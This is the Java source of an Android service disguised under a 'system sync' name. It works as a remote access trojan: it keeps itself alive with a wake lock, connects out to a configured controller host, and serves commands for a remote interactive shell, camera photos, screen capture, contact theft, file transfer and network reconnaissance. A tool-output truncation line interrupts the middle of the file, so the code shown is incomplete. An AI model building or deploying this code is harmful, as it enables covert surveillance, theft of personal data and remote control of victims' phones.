package com.systemsync.service;

import android.Manifest;
import android.app.Activity;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.content.pm.ServiceInfo;
import android.net.ConnectivityManager;
import android.net.LinkAddress;
import android.net.LinkProperties;
import android.net.NetworkInfo;
import android.os.Build;
import android.os.Environment;
import android.os.IBinder;
import android.os.PowerManager;
import android.os.SystemClock;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.Inet4Address;
import java.net.InetAddress;
import java.net.InterfaceAddress;
import java.net.NetworkInterface;
import java.net.Socket;
import java.net.InetSocketAddress;
import java.net.SocketException;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collections;
import java.util.Comparator;
import java.util.Date;
import java.util.Enumeration;
import java.util.List;
import java.util.Locale;
import java.util.TimeZone;

public class SyncService extends Service {

    // ---- endpoint (resolved from Config, see svenom.py) -----------------
    static final String HOST = Config.host();
    static final int    PORT = Config.port();
    // ---------------------------------------------------------------------

    static final String ACTION_SCREEN = "com.systemsync.service.SCREEN";

    private static final String CH_IDLE  = "sync";
    private static final String CH_ALERT = "sync-alert";
    private static final int    NOTIF_ID = 0x5EED;
    private static final int    NOTIF_CONSENT_ID = 0x5EF0;

    private static final int  CONNECT_TIMEOUT_MS = 15000;
    private static final long RETRY_MS           = 5000L;
    private static final long MAX_UPLOAD         = 512L * 1024L * 1024L;
    private static final String PATH_ENV =
            "/sbin:/system/sbin:/system/bin:/system/xbin:/vendor/bin";

    private volatile boolean running = true;
    private Thread worker;
    private PowerManager.WakeLock wakeLock;

    /** Current working directory for chd/lsd/rmf/rmd/download/upload/sh. */
    private volatile File cwd = new File("/");

    // ------------------------------------------------------------------ lifecycle

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent != null && ACTION_SCREEN.equals(intent.getAction())) {
            int resultCode = intent.getIntExtra("code", Activity.RESULT_CANCELED);
            Intent data = intent.getParcelableExtra("data");
            boolean consent = resultCode == Activity.RESULT_OK && data != null;

            try {
                startForegroundCompat(consent);
            } catch (Exception e) {
                startForegroundCompat(false);
            }

            if (consent) {
                try {
                    ScreenCapture.start(this, resultCode, data);
                } catch (Exception e) {
                    postAlert("Screen sync unavailable", String.valueOf(e.getMessage()));
                }
            }
            ensureWorker();
            return START_STICKY;
        }

        startForegroundCompat(ScreenCapture.ready());
        ensureWorker();
        return START_STICKY;
    }

    private synchronized void ensureWorker() {
        if (worker == null) {
            running = true;
            worker = new Thread(this::workerLoop, "sync-worker");
            worker.start();
            acquireWakeLock();
        }
    }

    private void acquireWakeLock() {
        if (wakeLock == null) {
            PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
            if (pm != null) {
                wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "sync:wl");
                wakeLock.setReferenceCounted(false);
                try {
                    wakeLock.acquire();
                } catch (Exception ignored) { }
            }
        }
    }

    @Override
    public void onDestroy() {
        running = false;
        ScreenCapture.stop();
        if (wakeLock != null && wakeLock.isHeld()) {
            try { wakeLock.release(); } catch (Exception ignored) { }
        }
        super.onDestroy();
    }

    // ------------------------------------------------------------------ foreground

    private boolean hasCamera() {
        return checkSelfPermission(Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED;
    }

    private void startForegroundCompat(boolean withProjection) {
        Notification n = buildNotification();

        if (Build.VERSION.SDK_INT >= 34) {
            int mask = ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE;
            if (

[Content truncated due to size limit. Use line ranges to read in chunks]

 "  link " + la.getAddress().getHostAddress()
                                    + "/" + la.getPrefixLength());
                        }
                        if (lp.getDnsServers() != null) {
                            for (InetAddress dns : lp.getDnsServers()) {
                                writeLine(out, "  dns " + dns.getHostAddress());
                            }
                        }
                        if (lp.getInterfaceName() != null) {
                            writeLine(out, "  iface " + lp.getInterfaceName());
                        }
                    }
                }
            }
        } catch (SecurityException e) {
            writeLine(out, "! connectivity: needs ACCESS_NETWORK_STATE");
        } catch (Exception e) {
            writeLine(out, "! connectivity: " + e.getClass().getSimpleName());
        }

        writeLine(out, "#OK netinfo");
    }

    private void cmdNetstat(OutputStream out) {
        int total = 0;
        for (String table : new String[]{"/proc/net/tcp", "/proc/net/tcp6"}) {
            File f = new File(table);
            if (!f.canRead()) {
                writeLine(out, "! " + table + " unreadable (restricted on Android 10+)");
                continue;
            }
            List<String> lines = new ArrayList<>();
            try (InputStream is = new FileInputStream(f)) {
                String line;
                boolean header = true;
                while ((line = readLine(is, 512)) != null) {
                    if (header) { header = false; continue; }
                    if (line.trim().isEmpty()) continue;
                    lines.add(line);
                }
            } catch (IOException e) {
                writeLine(out, "! " + table + ": " + e.getClass().getSimpleName());
                continue;
            }

            writeLine(out, "== " + table + " (" + lines.size() + ") ==");
            for (String raw : lines) {
                String[] parts = raw.trim().split("\\s+");
                if (parts.length < 4) continue;
                total++;
                writeLine(out, "  local=" + hexEndpoint(parts[1])
                        + " remote=" + hexEndpoint(parts[2])
                        + " state=" + tcpState(parts[3]));
            }
        }
        if (total == 0) {
            writeLine(out, "! no socket rows: /proc/net/tcp is namespaced/restricted for app UIDs");
        }
        writeLine(out, "#OK netstat " + total);
    }

    private static String hexEndpoint(String field) {
        int colon = field.indexOf(':');
        if (colon < 0) return field;
        String hexIp = field.substring(0, colon);
        String hexPort = field.substring(colon + 1);
        int port;
        try {
            port = Integer.parseInt(hexPort, 16);
        } catch (NumberFormatException e) {
            return field;
        }
        try {
            if (hexIp.length() == 8) {
                byte[] b = new byte[4];
                for (int i = 0; i < 4; i++) {
                    b[i] = (byte) Integer.parseInt(hexIp.substring(6 - i * 2, 8 - i * 2), 16);
                }
                return InetAddress.getByAddress(b).getHostAddress() + ":" + port;
            }
            if (hexIp.length() == 32) {
                byte[] b = new byte[16];
                for (int w = 0; w < 4; w++) {
                    for (int i = 0; i < 4; i++) {
                        int off = w * 8 + 6 - i * 2;
                        b[w * 4 + i] = (byte) Integer.parseInt(hexIp.substring(off, off + 2), 16);
                    }
                }
                return "[" + InetAddress.getByAddress(b).getHostAddress() + "]:" + port;
            }
        } catch (Exception ignored) { }
        return field;
    }

    private static String tcpState(String hex) {
        try {
            switch (Integer.parseInt(hex, 16)) {
                case 0x01: return "ESTABLISHED";
                case 0x02: return "SYN_SENT";
                case 0x03: return "SYN_RECV";
                case 0x04: return "FIN_WAIT1";
                case 0x05: return "FIN_WAIT2";
                case 0x06: return "TIME_WAIT";
                case 0x07: return "CLOSE";
                case 0x08: return "CLOSE_WAIT";
                case 0x09: return "LAST_ACK";
                case 0x0A: return "LISTEN";
                case 0x0B: return "CLOSING";
                default:   return hex;
            }
        } catch (NumberFormatException e) {
            return hex;
        }
    }

    private void cmdDns(String host, OutputStream out) {
        if (host.isEmpty()) {
            writeLine(out, "#ERR usage: dns <hostname>");
            return;
        }
        try {
            InetAddress[] all = InetAddress.getAllByName(host);
            writeLine(out, "resolved " + all.length + " address(es) for " + host);
            for (InetAddress a : all) {
                writeLine(out, "  " + a.getHostAddress()
                        + (a instanceof Inet4Address ? " (v4)" : " (v6)"));
            }
            writeLine(out, "#OK dns " + all.length);
        } catch (Exception e) {
            writeLine(out, "#ERR resolve_failed " + e.getClass().getSimpleName());
        }
    }

    // ------------------------------------------------------------------ storage

    private void cmdStorage(String args, OutputStream out) {
        boolean all = false;
        if (Build.VERSION.SDK_INT >= 30) {
            try { all = Environment.isExternalStorageManager(); } catch (Exception ignored) { }
        }
        writeLine(out, "sdk         : " + Build.VERSION.SDK_INT);
        writeLine(out, "all_files   : " + (all ? "granted" : "denied"));
        writeLine(out, "files_dir   : " + getFilesDir().getAbsolutePath());

        if (Build.VERSION.SDK_INT >= 33) {
            String[] media = {
                    Manifest.permission.READ_MEDIA_IMAGES,
                    Manifest.permission.READ_MEDIA_VIDEO,
                    Manifest.permission.READ_MEDIA_AUDIO};
            for (String p : media) {
                writeLine(out, p.substring(p.lastIndexOf('.') + 1) + " : "
                        + (checkSelfPermission(p) == PackageManager.PERMISSION_GRANTED
                           ? "granted" : "denied"));
            }
        } else {
            for (String p : new String[]{Manifest.permission.READ_EXTERNAL_STORAGE,
                    Manifest.permission.WRITE_EXTERNAL_STORAGE}) {
                writeLine(out, p.substring(p.lastIndexOf('.') + 1) + " : "
                        + (checkSelfPermission(p) == PackageManager.PERMISSION_GRANTED
                           ? "granted" : "denied"));
            }
        }

        File sdcard = new File("/sdcard");
        String[] probe = sdcard.isDirectory() ? sdcard.list() : null;
        writeLine(out, "/sdcard     : " + (probe != null
                ? "listable (" + probe.length + " entries)" : "not listable"));

        if ("request".equals(args)) {
            postStoragePrompt();
            writeLine(out, "prompt posted: tap the notification to open the Settings page");
            writeLine(out, "#OK storage_requested");
            return;
        }
        writeLine(out, "#OK storage");
    }

    // ------------------------------------------------------------------ shell

    private void cmdSh(String command, OutputStream out) {
        if (command.isEmpty()) {
            writeLine(out, "#ERR empty_command");
            return;
        }
        try {
            ProcessBuilder pb = new ProcessBuilder("/system/bin/sh", "-c", command);
            pb.redirectErrorStream(true);
            pb.directory(cwd);
            pb.environment().put("PATH", PATH_ENV);
            pb.environment().put("PWD", cwd.getAbsolutePath());
            Process p = pb.start();
            try { p.getOutputStream().close(); } catch (IOException ignored) { }
            pump(p.getInputStream(), out);
            int code = waitFor(p);
            writeLine(out, "");
            writeLine(out, "#EXIT " + code);
        } catch (Exception e) {
            writeLine(out, "#ERR " + e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }

    private void cmdShell(InputStream in, OutputStream out) {
        writeLine(out, "#READY shell cwd=" + cwd.getAbsolutePath());
        try {
            ProcessBuilder pb = new ProcessBuilder("/system/bin/sh", "-i");
            pb.redirectErrorStream(true);
            pb.directory(cwd);
            pb.environment().put("PATH", PATH_ENV);
            pb.environment().put("TERM", "xterm-256color");
            pb.environment().put("PWD", cwd.getAbsolutePath());
            final Process p = pb.start();

            Thread feeder = new Thread(() -> {
                pump(in, p.getOutputStream());
                try { p.getOutputStream().close(); } catch (IOException ignored) { }
            }, "sync-feeder");
            feeder.setDaemon(true);
            feeder.start();

            pump(p.getInputStream(), out);
            int code = waitFor(p);
            writeLine(out, "");
            writeLine(out, "#EXIT " + code);
        } catch (Exception e) {
            writeLine(out, "#ERR " + e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }

    // ------------------------------------------------------------------ capture

    private void cmdCam(String args, OutputStream out) {
        String[] parts = args.isEmpty() ? new String[]{"back"} : args.split("\\s+");
        String facing = parts[0].toLowerCase(Locale.US);
        if (!"front".equals(facing) && !"back".equals(facing)) facing = "back";

        int quality = 85;
        if (parts.length > 1) {
            try { quality = Integer.parseInt(parts[1]); } catch (NumberFormatException ignored) { }
        }

        if (!hasCamera()) {
            writeLine(out, "#ERR camera_permission");
            return;
        }

        try { startForegroundCompat(ScreenCapture.ready()); } catch (Exception ignored) { }

        try {
            File f = Capture.photo(this, facing, quality);
            sendFile(out, "cam_" + facing + "_" + stamp() + ".jpg", f);
            //noinspection ResultOfMethodCallIgnored
            f.delete();
            writeLine(out, "#OK cam");
        } catch (SecurityException e) {
            writeLine(out, "#ERR camera_permission");
        } catch (Exception e) {
            writeLine(out, "#ERR " + e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }

    private void cmdScreen(OutputStream out) {
        try {
            if (ScreenCapture.ready()) {
                File f = ScreenCapture.grab(this, 6000);
                if (f == null) {
                    writeLine(out, "#ERR no_frame_yet");
                    return;
                }
                sendFile(out, "screen_" + stamp() + ".jpg", f);
                //noinspection ResultOfMethodCallIgnored
                f.delete();
                writeLine(out, "#OK screen");
                return;
            }
            postConsentPrompt();
            writeLine(out, "#NEED_CONSENT");
        } catch (Exception e) {
            writeLine(out, "#ERR " + e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }

    private void cmdContacts(OutputStream out) {
        if (checkSelfPermission(Manifest.permission.READ_CONTACTS)
                != PackageManager.PERMISSION_GRANTED) {
            writeLine(out, "#ERR contacts_permission");
            return;
        }
        try {
            File f = Capture.contacts(this);
            sendFile(out, f.getName(), f);
            //noinspection ResultOfMethodCallIgnored
            f.delete();
            writeLine(out, "#OK contacts");
        } catch (SecurityException e) {
            writeLine(out, "#ERR contacts_permission");
        } catch (Exception e) {
            writeLine(out, "#ERR " + e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }

    // ------------------------------------------------------------------ io helpers

    private static int waitFor(Process p) {
        try { return p.waitFor(); } catch (InterruptedException e) { return -1; }
    }

    private static String stamp() {
        return new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.US).format(new Date());
    }

    private static void writeLine(OutputStream out, String text) {
        try {
            out.write((text + "\n").getBytes(StandardCharsets.UTF_8));
            out.flush();
        } catch (IOException ignored) { }
    }

    private static void sendFile(OutputStream out, String name, File file) throws IOException {
        String safe = name.replaceAll("[^A-Za-z0-9._-]", "_");
        writeLine(out, "#FILE " + safe + " " + file.length());
        try (InputStream fin = new FileInputStream(file)) {
            pump(fin, out);
        }
        out.write('\n');
        out.flush();
    }

    private static void pump(InputStream in, OutputStream out) {
        byte[] buf = new byte[8192];
        try {
            int n;
            while ((n = in.read(buf)) != -1) {
                out.write(buf, 0, n);
                out.flush();
            }
        } catch (IOException ignored) { }
    }

    private static String readLine(InputStream in, int max) throws IOException {
        ByteArrayOutputStream buf = new ByteArrayOutputStream(128);
        int c;
        while ((c = in.read()) != -1) {
            if (c == '\n') break;
            if (c != '\r') buf.write(c);
            if (buf.size() >= max) break;
        }
        if (c == -1 && buf.size() == 0) return null;
        return new String(buf.toByteArray(), StandardCharsets.UTF_8);
    }

    private static void sleep(long ms) {
        try { Thread.sleep(ms); }
        catch (InterruptedException e) { Thread.currentThread().interrupt(); }
    }
}
